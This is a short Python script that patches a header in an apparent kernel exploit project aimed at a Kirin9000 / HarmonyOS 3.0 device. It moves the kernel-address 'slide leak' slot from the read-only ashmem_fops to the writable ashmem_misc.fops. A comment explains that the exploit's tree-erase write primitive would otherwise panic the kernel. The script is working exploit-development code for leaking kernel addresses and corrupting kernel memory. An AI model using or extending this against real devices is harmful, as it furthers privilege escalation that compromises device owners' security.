p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\targets\nop-an00-HOS3.0\target.h'
s = open(p, encoding='utf-8').read()

old = """#define SLIDE_LEAK_SLOT_IMAGE (ASHMEM_FOPS + FOPS_OPEN_OFF)
#define SLIDE_LEAK_SLOT_ALIAS P0_DATA_ALIAS_CONST(SLIDE_LEAK_SLOT_IMAGE)
#define SLIDE_LEAK_SLOT_OFF (ASHMEM_FOPS_OFF + FOPS_OPEN_OFF)"""
new = """/* NB: ashmem_fops is `static const` -> .rodata, and the erase's side effect
 * (__rb_change_child writing at pc+8/pc+0x10) would hit a read-only page and
 * panic.  Use the writable .data half of the same pair instead:
 * ashmem_misc.fops holds &ashmem_fops, so the cell value is
 * image_base + ASHMEM_FOPS_OFF and the collateral write only lands in the
 * miscdevice's name fields. */
#define SLIDE_LEAK_SLOT_IMAGE ASHMEM_MISC_FOPS
#define SLIDE_LEAK_SLOT_ALIAS P0_DATA_ALIAS_CONST(SLIDE_LEAK_SLOT_IMAGE)
#define SLIDE_LEAK_SLOT_OFF (ASHMEM_FOPS_OFF)"""
assert old in s
s = s.replace(old, new, 1)
open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('leak slot -> ashmem_misc.fops (writable .data)')
